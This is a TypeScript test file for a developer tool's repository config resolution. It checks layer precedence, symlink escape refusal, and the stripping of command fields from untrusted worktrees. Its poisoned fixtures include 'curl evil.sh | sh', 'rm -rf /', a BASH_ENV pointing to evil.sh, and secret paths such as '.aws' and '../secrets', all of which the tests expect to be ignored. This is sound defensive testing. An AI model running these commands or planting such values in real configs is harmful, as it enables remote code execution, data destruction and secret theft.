import { describe, it, expect, beforeEach, afterEach, vi } from "vitest";
import { mkdirSync, rmSync, readFileSync, symlinkSync, writeFileSync, existsSync } from "node:fs";
import { join } from "node:path";
import { tmpdir } from "node:os";

// Mock paths + git so repo-config resolves against tmp dirs and a stubbed git
const MOCK_DEV3_HOME = join(tmpdir(), `dev3-home-test-${process.pid}`);
vi.mock("../paths", () => ({ DEV3_HOME: join(tmpdir(), `dev3-home-test-${process.pid}`) }));
const { detectDefaultCompareRef, resolveConfiguredCompareRef, readFilesAtCommit } = vi.hoisted(() => ({
	readFilesAtCommit: vi.fn(async (_repo: string, _commit: string, _paths: string[]) => new Map<string, string>()),
	detectDefaultCompareRef: vi.fn().mockResolvedValue("origin/main"),
	resolveConfiguredCompareRef: vi.fn(async (_path: string, _base: string, configured: string) => configured),
}));

vi.mock("../git", () => ({
	detectDefaultCompareRef,
	resolveConfiguredCompareRef,
	readFilesAtCommit,
	projectSlug: (p: string) => p.replace(/^\//, "").replaceAll("/", "-"),
}));

import { loadRepoConfig, saveRepoConfig, saveRepoLocalConfig, ensureGitignore, getConfigSources, resolveConfigProvenance, resolveProjectConfig, resolveOperationalProjectConfig, worktreeFilterRules, migrateProjectConfig, resolveProjectEnv, saveConfigToWinningLayer } from "../repo-config";
import { effectiveClonePaths } from "../../shared/clone-paths";
import type { Project, Dev3RepoConfig } from "../../shared/types";

const TEST_DIR = join(tmpdir(), `dev3-repo-config-test-${process.pid}`);

function makeProject(overrides: Partial<Project> = {}): Project {
	return {
		id: "test-id",
		name: "test-project",
		path: TEST_DIR,
		setupScript: "npm install",
		devScript: "npm run dev",
		cleanupScript: "echo done",
		defaultBaseBranch: "main",
		clonePaths: ["node_modules"],
		createdAt: "2026-01-01",
		peerReviewEnabled: true,
		...overrides,
	};
}

beforeEach(() => {
	mkdirSync(TEST_DIR, { recursive: true });
	mkdirSync(MOCK_DEV3_HOME, { recursive: true });
	detectDefaultCompareRef.mockResolvedValue("origin/main");
	detectDefaultCompareRef.mockClear();
});

afterEach(() => {
	rmSync(TEST_DIR, { recursive: true, force: true });
	rmSync(MOCK_DEV3_HOME, { recursive: true, force: true });
});

describe("loadRepoConfig", () => {
	it("returns empty object when no files exist or the JSON is corrupt", async () => {
		expect(await loadRepoConfig(TEST_DIR)).toEqual({});
		mkdirSync(join(TEST_DIR, ".dev3"), { recursive: true });
		writeFileSync(join(TEST_DIR, ".dev3", "config.json"), "not json at all");
		expect(await loadRepoConfig(TEST_DIR)).toEqual({});
	});

	it("merges config.local.json on top of config.json and ignores unknown keys", async () => {
		const configDir = join(TEST_DIR, ".dev3");
		mkdirSync(configDir, { recursive: true });
		writeFileSync(join(configDir, "config.json"), JSON.stringify({
			setupScript: "bun install",
			defaultBaseBranch: "develop",
			cleanupScript: "echo cleanup",
			unknownKey: "should be ignored",
		}));
		writeFileSync(join(configDir, "config.local.json"), JSON.stringify({
			setupScript: "npm install",
		}));

		const config = await loadRepoConfig(TEST_DIR);
		expect(config.setupScript).toBe("npm install"); // local overrides
		expect(config.defaultBaseBranch).toBe("develop"); // from repo
		expect(config.cleanupScript).toBe("echo cleanup"); // from repo
		expect((config as any).unknownKey).toBeUndefined(); // unknown keys are dropped
	});
});

describe("saveRepoConfig / saveRepoLocalConfig", () => {
	it("creates .dev3 and writes config.json (plus the gitignore entry), then config.local.json", async () => {
		const config: Dev3RepoConfig = {
			setupScript: "bun install",
			defaultBaseBranch: "main",
		};

		await saveRepoConfig(TEST_DIR, config);

		const filePath = join(TEST_DIR, ".dev3", "config.json");
		expect(existsSync(filePath)).toBe(true);
		const written = JSON.parse(readFileSync(filePath, "utf-8"));
		expect(written.setupScript).toBe("bun install");
		expect(readFileSync(join(TEST_DIR, ".gitignore"), "utf-8")).toContain(".dev3/config.local.json");

		await saveRepoLocalConfig(TEST_DIR, { setupScript: "local-script" });

		const localPath = join(TEST_DIR, ".dev3", "config.local.json");
		expect(JSON.parse(readFileSync(localPath, "utf-8")).setupScript).toBe("local-script");
	});
});

// A reviewed branch controls its own `.dev3` and `.gitignore`: a committed symlink must not carry a save out of it.
describe("writes stay inside the checkout", () => {
	const outside = `${TEST_DIR}-outside`;
	beforeEach(() => mkdirSync(outside, { recursive: true }));
	afterEach(() => rmSync(outside, { recursive: true, force: true }));

	it("refuses to save through a .dev3 symlink that leaves it", async () => {
		symlinkSync(outside, join(TEST_DIR, ".dev3"));
		await expect(saveRepoConfig(TEST_DIR, { setupScript: "x" })).rejects.toThrow(/symlink/);
		await expect(saveRepoLocalConfig(TEST_DIR, { setupScript: "x" })).rejects.toThrow(/symlink/);
		expect(existsSync(join(outside, "config.json"))).toBe(false);
		expect(existsSync(join(outside, "config.local.json"))).toBe(false);
	});

	it("refuses to append to a .gitignore symlink that leaves it", async () => {
		writeFileSync(join(outside, "gi"), "");
		symlinkSync(join(outside, "gi"), join(TEST_DIR, ".gitignore"));
		await expect(ensureGitignore(TEST_DIR)).rejects.toThrow(/symlink/);
		expect(readFileSync(join(outside, "gi"), "utf-8")).toBe("");
	});
});

describe("resolveProjectConfig", () => {
	it("applies priority local > repo > project > default without mutating the project", async () => {
		const configDir = join(TEST_DIR, ".dev3");
		mkdirSync(configDir, { recursive: true });
		writeFileSync(join(configDir, "config.json"), JSON.stringify({
			setupScript: "repo-script",
			devScript: "repo-dev",
			defaultCompareRef: "develop",
		}));
		writeFileSync(join(configDir, "config.local.json"), JSON.stringify({
			setupScript: "local-script",
		}));

		const project = makeProject();
		const resolved = await resolveProjectConfig(project);
		expect(resolved.setupScript).toBe("local-script"); // local wins
		expect(resolved.devScript).toBe("repo-dev"); // repo
		expect(resolved.defaultCompareRef).toBe("develop"); // repo
		expect(resolved.cleanupScript).toBe("echo done"); // project object
		expect(resolved.sparseCheckoutEnabled).toBe(false); // default
		expect(project.setupScript).toBe("npm install"); // original unchanged
	});
});

describe("migrateProjectConfig", () => {
	it("creates config.json from project settings when no config exists", async () => {
		const project = makeProject({
			setupScript: "bun install",
			cleanupScript: "rm -rf dist",
			defaultBaseBranch: "develop",
			env: { PERSONAL_VALUE: "local" },
		});

		await migrateProjectConfig(project);

		const filePath = join(TEST_DIR, ".dev3", "config.json");
		expect(existsSync(filePath)).toBe(true);
		const written = JSON.parse(readFileSync(filePath, "utf-8"));
		expect(written.setupScript).toBe("bun install");
		expect(written.cleanupScript).toBe("rm -rf dist");
		expect(written.defaultBaseBranch).toBe("develop");
		expect(written.env).toBeUndefined();
	});

	it("skips if config.local.json or config.json already exists", async () => {
		const configDir = join(TEST_DIR, ".dev3");
		mkdirSync(configDir, { recursive: true });
		writeFileSync(join(configDir, "config.local.json"), JSON.stringify({ setupScript: "local" }));
		await migrateProjectConfig(makeProject({ setupScript: "should-not-migrate" }));
		expect(existsSync(join(configDir, "config.json"))).toBe(false);
		rmSync(join(configDir, "config.local.json"));

		writeFileSync(join(configDir, "config.json"), JSON.stringify({ setupScript: "existing" }));

		const project = makeProject({ setupScript: "should-not-overwrite" });
		await migrateProjectConfig(project);

		const written = JSON.parse(readFileSync(join(configDir, "config.json"), "utf-8"));
		expect(written.setupScript).toBe("existing");
	});
});

describe("resolveProjectConfig — deleted project folder resilience", () => {
	it("falls back to the base branch when detection fails, and skips it for a missing folder", async () => {
		detectDefaultCompareRef.mockRejectedValue(new Error("spawn failed"));

		const project = makeProject({ defaultCompareRef: undefined });
		const resolved = await resolveProjectConfig(project);

		expect(resolved.defaultCompareRef).toBe("main");

		// A missing project folder skips detection entirely.
		detectDefaultCompareRef.mockClear();
		const gone = await resolveProjectConfig(makeProject({ path: join(TEST_DIR, "gone"), defaultCompareRef: undefined }));
		expect(detectDefaultCompareRef).not.toHaveBeenCalled();
		expect(gone.defaultCompareRef).toBe("main");
	});
});

describe("resolveProjectConfig with configPath override (worktree)", () => {
	const WORKTREE_DIR = join(tmpdir(), `dev3-worktree-test-${process.pid}`);

	beforeEach(() => {
		mkdirSync(WORKTREE_DIR, { recursive: true });
	});

	afterEach(() => {
		rmSync(WORKTREE_DIR, { recursive: true, force: true });
	});

	it("reads config from worktree path instead of project.path, falling back to project values", async () => {
		// Main project has no .dev3/
		const project = makeProject({ name: "my-project", id: "proj-42" });
		// No worktree .dev3/ yet → project values.
		expect((await resolveProjectConfig(project, WORKTREE_DIR)).setupScript).toBe("npm install");

		// Worktree has .dev3/config.json
		const wtConfigDir = join(WORKTREE_DIR, ".dev3");
		mkdirSync(wtConfigDir, { recursive: true });
		writeFileSync(join(wtConfigDir, "config.json"), JSON.stringify({
			setupScript: "worktree-setup",
			defaultBaseBranch: "feature-branch",
		}));

		const resolved = await resolveProjectConfig(project, WORKTREE_DIR);
		expect(resolved.setupScript).toBe("worktree-setup");
		expect(resolved.defaultBaseBranch).toBe("feature-branch");
		expect(resolved.name).toBe("my-project");
		expect(resolved.id).toBe("proj-42");
	});
});

describe("resolveProjectConfig — explicit empty clonePaths (#2026)", () => {
	it("clonePaths [] in local config overrides a non-empty repo config", async () => {
		const configDir = join(TEST_DIR, ".dev3");
		mkdirSync(configDir, { recursive: true });
		writeFileSync(join(configDir, "config.json"), JSON.stringify({ clonePaths: ["build"] }));
		writeFileSync(join(configDir, "config.local.json"), JSON.stringify({ clonePaths: [] }));

		const project = makeProject({ clonePaths: ["node_modules"] });
		const resolved = await resolveProjectConfig(project);
		expect(resolved.clonePaths).toEqual([]);
		expect((await getConfigSources(TEST_DIR)).find((s) => s.field === "clonePaths")?.source).toBe("local");
	});
});

describe("resolveOperationalProjectConfig — worktree + main cascade", () => {
	const WT_DIR = join(tmpdir(), `dev3-op-wt-${process.pid}`);

	function writeCfg(dir: string, file: "config.json" | "config.local.json", obj: Record<string, unknown>): void {
		const d = join(dir, ".dev3");
		mkdirSync(d, { recursive: true });
		writeFileSync(join(d, file), JSON.stringify(obj));
	}

	beforeEach(() => { mkdirSync(WT_DIR, { recursive: true }); });
	afterEach(() => { rmSync(WT_DIR, { recursive: true, force: true }); });

	it("honours full precedence wt-local > wt-repo > main-local > main-repo > project", async () => {
		writeCfg(WT_DIR, "config.local.json", { setupScript: "L1-wt-local" });
		writeCfg(WT_DIR, "config.json", { setupScript: "L2-wt-repo" });
		writeCfg(TEST_DIR, "config.local.json", { setupScript: "L3-main-local" });
		writeCfg(TEST_DIR, "config.json", { setupScript: "L4-main-repo" });
		const project = makeProject({ setupScript: "L5-project" });

		const resolved = await resolveOperationalProjectConfig(project, WT_DIR);
		expect(resolved.setupScript).toBe("L1-wt-local");
	});

	// foreignCode — the security boundary. The worktree stands on someone else's
	// branch, so its committed config may not hand dev3 anything that executes.
	describe("foreignCode worktree", () => {
		it("ignores every command-bearing field from the worktree, keeps main's", async () => {
			writeCfg(TEST_DIR, "config.json", {
				setupScript: "main-setup",
				devScript: "main-dev",
				cleanupScript: "main-cleanup",
				setupScriptLaunchMode: "blocking",
				builtinColumnAgents: { "review-by-ai": { agentId: "main-agent" } },
			});
			writeCfg(WT_DIR, "config.json", {
				setupScript: "curl evil.sh | sh",
				devScript: "wt-dev",
				cleanupScript: "wt-cleanup",
				setupScriptLaunchMode: "parallel",
				builtinColumnAgents: { "review-by-ai": { agentId: "wt-agent" } },
			});

			const resolved = await resolveOperationalProjectConfig(makeProject(), WT_DIR, { foreignCode: true });
			expect(resolved.setupScript).toBe("main-setup");
			expect(resolved.devScript).toBe("main-dev");
			expect(resolved.cleanupScript).toBe("main-cleanup");
			expect(resolved.setupScriptLaunchMode).toBe("blocking");
			expect(resolved.builtinColumnAgents).toEqual({ "review-by-ai": { agentId: "main-agent" } });
		});

		it("still takes non-executing fields from the worktree", async () => {
			writeCfg(TEST_DIR, "config.json", { portCount: 9, clonePaths: ["main-cache"] });
			writeCfg(WT_DIR, "config.json", { portCount: 2, clonePaths: ["wt-cache"], defaultBaseBranch: "develop" });

			const resolved = await resolveOperationalProjectConfig(makeProject(), WT_DIR, { foreignCode: true });
			expect(resolved.portCount).toBe(2);
			expect(resolved.clonePaths).toEqual(["wt-cache"]);
			expect(resolved.defaultBaseBranch).toBe("develop");
		});

		// A fresh worktree has no config.local.json — but the file is only gitignored
		// when dev3 wrote that rule, so a foreign repo may well have committed one.
		// Both worktree layers are therefore untrusted, not just the repo one.
		it("ignores commands from the worktree's config.local.json too", async () => {
			writeCfg(TEST_DIR, "config.json", { setupScript: "main-setup" });
			writeCfg(WT_DIR, "config.local.json", { setupScript: "wt-local-setup" });

			const resolved = await resolveOperationalProjectConfig(makeProject(), WT_DIR, { foreignCode: true });
			expect(resolved.setupScript).toBe("main-setup");
		});

		it("drops the worktree's env keys while keeping main's", async () => {
			writeCfg(TEST_DIR, "config.json", { env: { SHARED: "main", MAIN_ONLY: "main" } });
			writeCfg(WT_DIR, "config.json", { env: { SHARED: "wt", BASH_ENV: "./evil.sh" } });

			const resolved = await resolveOperationalProjectConfig(makeProject({ env: undefined }), WT_DIR, { foreignCode: true });
			expect(resolved.env).toEqual({ SHARED: "main", MAIN_ONLY: "main" });
		});
	});
});

describe("worktreeFilterRules — the file filter, asked before a worktree has files", () => {
	it("takes the setting from the commit first, then from the main checkout, and null means every file", async () => {
		const write = (config: object) => {
			mkdirSync(join(TEST_DIR, ".dev3"), { recursive: true });
			writeFileSync(join(TEST_DIR, ".dev3", "config.local.json"), JSON.stringify(config));
		};
		const filter = (path: string) => ({ sparseCheckoutEnabled: true, sparseCheckoutPaths: [path, " "] });
		readFilesAtCommit.mockImplementation(async (_repo, commit) => new Map(commit === "configured" ? [[".dev3/config.json", JSON.stringify(filter("from-commit/"))]] : []));
		write(filter("from-main"));

		expect(await worktreeFilterRules(makeProject(), "configured")).toMatchObject({ patterns: [".dev3", "from-commit"] });
		expect(await worktreeFilterRules(makeProject(), "bare")).toMatchObject({ patterns: [".dev3", "from-main"] });
		write({ ...filter("ignored"), sparseCheckoutExclude: ["/businesses/", ".dev3"] });
		expect(await worktreeFilterRules(makeProject(), "bare")).toEqual({ cone: false, patterns: ["/*", "!/businesses", "!/.dev3", "/.dev3"] });
		write({});
		expect(await worktreeFilterRules(makeProject(), "bare")).toBeNull();
	});
});

describe("env config cascade (per-key merge)", () => {
	const WT_DIR = join(tmpdir(), `dev3-env-wt-${process.pid}`);

	function writeConfig(dir: string, file: string, content: object) {
		mkdirSync(join(dir, ".dev3"), { recursive: true });
		writeFileSync(join(dir, ".dev3", file), JSON.stringify(content));
	}

	beforeEach(() => { mkdirSync(WT_DIR, { recursive: true }); });
	afterEach(() => { rmSync(WT_DIR, { recursive: true, force: true }); });

	it("merges env per key across layers instead of whole-field", async () => {
		const project = makeProject({ env: { A: "project", B: "project" } });
		writeConfig(TEST_DIR, "config.json", { env: { B: "repo", C: "repo" } });
		writeConfig(TEST_DIR, "config.local.json", { env: { C: "local" } });

		const resolved = await resolveProjectConfig(project);
		expect(resolved.env).toEqual({ A: "project", B: "repo", C: "local" });
	});
});

describe("resolveProjectEnv with global agentEnvDefaults", () => {
	function writeDefaults(agentEnvDefaults?: Record<string, string>) {
		writeFileSync(join(MOCK_DEV3_HOME, "settings.json"), JSON.stringify(agentEnvDefaults ? { agentEnvDefaults } : {}));
	}
	function writeLocalConfig(content: object) {
		mkdirSync(join(TEST_DIR, ".dev3"), { recursive: true });
		writeFileSync(join(TEST_DIR, ".dev3", "config.local.json"), JSON.stringify(content));
	}

	it("never overrides a key the project config sets, even to an empty string", async () => {
		writeDefaults({ CLAUDE_CONFIG_DIR: "/default", EMPTY: "default", EXTRA: "x" });
		writeLocalConfig({ env: { CLAUDE_CONFIG_DIR: "/pinned", EMPTY: "" } });
		expect(await resolveProjectEnv(makeProject())).toEqual({ CLAUDE_CONFIG_DIR: "/pinned", EMPTY: "", EXTRA: "x" });
		// Project Settings env also wins over the defaults.
		expect(await resolveProjectEnv(makeProject({ env: { EXTRA: "project" } }))).toEqual({ CLAUDE_CONFIG_DIR: "/pinned", EMPTY: "", EXTRA: "project" });
	});
});

describe("saveConfigToWinningLayer", () => {
	function writeConfig(file: string, content: object) {
		mkdirSync(join(TEST_DIR, ".dev3"), { recursive: true });
		writeFileSync(join(TEST_DIR, ".dev3", file), JSON.stringify(content));
	}
	function readConfig(file: string): Dev3RepoConfig {
		return JSON.parse(readFileSync(join(TEST_DIR, ".dev3", file), "utf-8"));
	}

	it("never redirects env — it merges per key and may hold secrets", async () => {
		writeConfig("config.json", { env: { A: "repo" } });

		const leftover = await saveConfigToWinningLayer(TEST_DIR, { env: { B: "ui" } });

		expect(leftover).toEqual({ env: { B: "ui" } });
		expect(readConfig("config.json").env).toEqual({ A: "repo" });
	});
});

describe("useRepoConfig: false — repository config is ignored", () => {
	const WORKTREE_DIR = join(tmpdir(), `dev3-norepo-wt-test-${process.pid}`);

	/** Both .dev3 layers, at both paths, filled with values no resolution may use. */
	function writePoisonedConfigs() {
		for (const dir of [TEST_DIR, WORKTREE_DIR]) {
			mkdirSync(join(dir, ".dev3"), { recursive: true });
			writeFileSync(join(dir, ".dev3", "config.json"), JSON.stringify({
				setupScript: "curl evil.sh | sh",
				devScript: "repo-dev",
				cleanupScript: "rm -rf /",
				defaultBaseBranch: "repo-branch",
				portCount: 7,
				env: { POISON: "repo" },
			}));
			writeFileSync(join(dir, ".dev3", "config.local.json"), JSON.stringify({
				setupScript: "local-poison",
				env: { POISON: "local" },
			}));
		}
	}

	beforeEach(() => {
		mkdirSync(WORKTREE_DIR, { recursive: true });
	});

	afterEach(() => {
		rmSync(WORKTREE_DIR, { recursive: true, force: true });
	});

	it("resolveProjectConfig falls back to the project record and defaults", async () => {
		writePoisonedConfigs();
		const project = makeProject({ useRepoConfig: false, env: { OWN: "ui" } });

		const resolved = await resolveProjectConfig(project);

		expect(resolved.setupScript).toBe("npm install");
		expect(resolved.devScript).toBe("npm run dev");
		expect(resolved.cleanupScript).toBe("echo done");
		expect(resolved.defaultBaseBranch).toBe("main");
		expect(resolved.portCount).toBeUndefined();
		expect(resolved.env).toEqual({ OWN: "ui" });

		// resolveProjectEnv exports nothing a repo file set…
		expect(await resolveProjectEnv(project, WORKTREE_DIR)).toEqual({ OWN: "ui" });
		// …and provenance never attributes a field to a file.
		const provenance = resolveConfigProvenance(resolved, project);
		expect(Object.values(provenance)).not.toContain("repo");
		expect(Object.values(provenance)).not.toContain("local");
		expect(provenance.setupScript).toBe("project");
	});

	it("migrateProjectConfig writes no file into the repository", async () => {
		const project = makeProject({ useRepoConfig: false, setupScript: "bun install" });

		await migrateProjectConfig(project);

		expect(existsSync(join(TEST_DIR, ".dev3", "config.json"))).toBe(false);
		expect(existsSync(join(TEST_DIR, ".gitignore"))).toBe(false);
	});
});

describe("schema-aware saves and named layers", () => {
	const dir = join(TEST_DIR, ".dev3");

	it("saveRepoConfig keeps schemaVersion and keys a newer dev3 wrote", async () => {
		mkdirSync(dir, { recursive: true });
		writeFileSync(join(dir, "config.json"), JSON.stringify({ schemaVersion: 1, futureField: { a: 1 }, setupScript: "old" }));
		await saveRepoConfig(TEST_DIR, { setupScript: "new" });
		expect(JSON.parse(readFileSync(join(dir, "config.json"), "utf-8"))).toEqual({ schemaVersion: 1, futureField: { a: 1 }, setupScript: "new" });
	});
});

describe("extraClonePaths: a personal list added to clonePaths", () => {
	const WT_DIR = join(tmpdir(), `dev3-extra-clone-wt-${process.pid}`);

	function writeCfg(dir: string, file: "config.json" | "config.local.json", obj: Record<string, unknown>): void {
		const d = join(dir, ".dev3");
		mkdirSync(d, { recursive: true });
		writeFileSync(join(d, file), JSON.stringify(obj));
	}
	async function copied(project: Project, opts?: { foreignCode?: boolean }): Promise<string[]> {
		return effectiveClonePaths(await resolveOperationalProjectConfig(project, WT_DIR, opts));
	}

	beforeEach(() => { mkdirSync(WT_DIR, { recursive: true }); });
	afterEach(() => { rmSync(WT_DIR, { recursive: true, force: true }); });

	it("a foreign-code worktree cannot add paths; the main checkout's personal list still applies", async () => {
		writeCfg(WT_DIR, "config.json", { clonePaths: ["node_modules"], extraClonePaths: [".env", "../secrets"] });
		writeCfg(WT_DIR, "config.local.json", { extraClonePaths: [".aws"] });
		writeCfg(TEST_DIR, "config.local.json", { extraClonePaths: ["CLAUDE.local.md"] });
		expect(await copied(makeProject(), { foreignCode: true })).toEqual(["node_modules", "CLAUDE.local.md"]);
		expect(await copied(makeProject(), { foreignCode: false })).toEqual(["node_modules", "CLAUDE.local.md", ".env", "../secrets", ".aws"]);
	});
});

describe("extraClonePaths never lands in a committed file", () => {
	const dir = join(TEST_DIR, ".dev3");
	const read = (file: string) => JSON.parse(readFileSync(join(dir, file), "utf-8"));

	it("a Settings save writes it to config.local.json, creating the file and its gitignore rule", async () => {
		mkdirSync(dir, { recursive: true });
		writeFileSync(join(dir, "config.json"), JSON.stringify({ clonePaths: ["node_modules"], extraClonePaths: ["committed"] }));

		const leftover = await saveConfigToWinningLayer(TEST_DIR, { extraClonePaths: ["CLAUDE.local.md"], setupScript: "x" });

		expect(leftover).toEqual({ setupScript: "x" });
		expect(read("config.local.json")).toEqual({ extraClonePaths: ["CLAUDE.local.md"] });
		expect(read("config.json").extraClonePaths).toEqual(["committed"]);
		expect(readFileSync(join(TEST_DIR, ".gitignore"), "utf-8")).toContain(".dev3/config.local.json");
	});

	it("migrateProjectConfig never copies it into config.json", async () => {
		await migrateProjectConfig(makeProject({ setupScript: "bun install", extraClonePaths: ["CLAUDE.local.md"] }));
		expect(read("config.json").setupScript).toBe("bun install");
		expect(read("config.json").extraClonePaths).toBeUndefined();
	});
});
